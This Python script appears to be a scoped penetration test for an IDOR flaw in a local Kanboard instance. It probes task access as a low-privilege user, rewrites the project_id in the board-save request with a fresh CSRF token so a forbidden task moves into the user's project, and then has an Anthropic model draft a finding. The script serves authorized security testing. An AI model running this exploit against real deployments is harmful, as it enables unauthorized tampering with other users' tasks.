from urllib.parse import urlparse
import os
import re
import html
import requests
from dotenv import load_dotenv
from anthropic import Anthropic

TARGET = "http://localhost:8080"
ALLOWED_HOSTS = ["localhost", "127.0.0.1"]


def check_scope(target):
    """Refuse to run against anything outside the approved local scope."""
    host = urlparse(target).hostname
    if host not in ALLOWED_HOSTS:
        print(f"[BLOCKED] {host} is not in the allowed scope. Refusing to run.")
        exit()
    print(f"[OK] Target in scope: {host}")


check_scope(TARGET)

load_dotenv()
KB_SID = os.getenv("KB_SID")

if KB_SID:
    print("[OK] KB_SID loaded from .env")
else:
    print("[ERROR] KB_SID not found in .env")
    exit()

cookies = {"KB_SID": KB_SID}

# --- Recon: probe which tasks the low-privilege user (alice) can read ---
print("[*] Probing tasks 1-10 as alice...")
results = []
for task_id in range(1, 11):
    url = f"{TARGET}/task/{task_id}"
    r = requests.get(url, cookies=cookies, allow_redirects=False)
    match = re.search(r"<title>(.*?)</title>", r.text, re.DOTALL)
    if match:
        title = match.group(1).strip()
    else:
        title = "(no title)"
    results.append({"task_id": task_id, "status": r.status_code, "title": title})
    print(f"  task {task_id}: status {r.status_code}, title: {title}")


# --- Helper: perform a board 'save' (move) as alice. This is the IDOR endpoint. ---
def move_task(task_id, project_id, column_id, swimlane_id):
    # Reload the board to get a fresh single-use CSRF token.
    board = requests.get(f"{TARGET}/board/1", cookies=cookies, allow_redirects=False)
    m = re.search(r'data-save-url="([^"]+)"', board.text)
    save_url = html.unescape(m.group(1))
    save_url = re.sub(r"project_id=\d+", f"project_id={project_id}", save_url)
    payload = {"task_id": task_id, "column_id": column_id, "swimlane_id": swimlane_id, "position": 1}
    headers = {"X-Requested-With": "XMLHttpRequest"}
    resp = requests.post(TARGET + save_url, cookies=cookies, json=payload, headers=headers, allow_redirects=False)
    return resp.status_code


# --- Validation: test the write-path IDOR on a task alice cannot read ---
TARGET_TASK = 3

read_status = None
for row in results:
    if row["task_id"] == TARGET_TASK:
        read_status = row["status"]

# Exploit: alice moves a forbidden task into her own project (Project A).
print(f"\n[!] Exploit: alice moves forbidden task {TARGET_TASK} into Project A...")
write_status = move_task(TARGET_TASK, project_id=1, column_id=1, swimlane_id=1)
print(f"   Read access to task {TARGET_TASK} (probe): {read_status}")
print(f"   Write access to task {TARGET_TASK} (move): {write_status}")

if write_status in (200, 201) and read_status == 403:
    print(f"[VULNERABLE] IDOR confirmed: task {TARGET_TASK} is read-denied ({read_status}),")
    print(f"             but alice moved it (write accepted, {write_status}).")
else:
    print("[INFO] No clear IDOR from these results.")

# Direction analysis: can alice write to a project she is NOT a member of? (expected: 403)
push_status = move_task(TARGET_TASK, project_id=2, column_id=5, swimlane_id=2)
print(f"[*] Can alice write to Project B? -> status {push_status} (403 = correctly blocked)")

# --- AI analysis: let Claude turn the raw findings into a written vulnerability report ---
client = Anthropic()

findings_summary = f"""
Target: Kanboard (self-hosted test instance on localhost)
Low-privilege user: alice (member of Project A only)

Automated agent observations:
- Reading task {TARGET_TASK} as alice: HTTP {read_status} (read access denied).
- Submitting a board 'save' move for task {TARGET_TASK} as alice: HTTP {write_status} (write accepted).
- Submitting a 'save' to Project B (alice is not a member): HTTP {push_status} (write denied).
"""

print("\n[*] Asking Claude to analyze the findings...")
response = client.messages.create(
    model="claude-haiku-5-5",
    max_tokens=3000,
    messages=[{
        "role": "user",
        "content": (
            "You are a penetration testing assistant analyzing results from an "
            "automated access-control (IDOR) test against an authorized test instance. "
            "Write a concise vulnerability finding with these sections: Title, Severity, "
            "Description, Impact, and Remediation. Be precise and technical.\n\n"
            + findings_summary
        ),
    }],
)
print("\n===== AI-generated finding =====")
for block in response.content:
    if block.type == "text":
        print(block.text)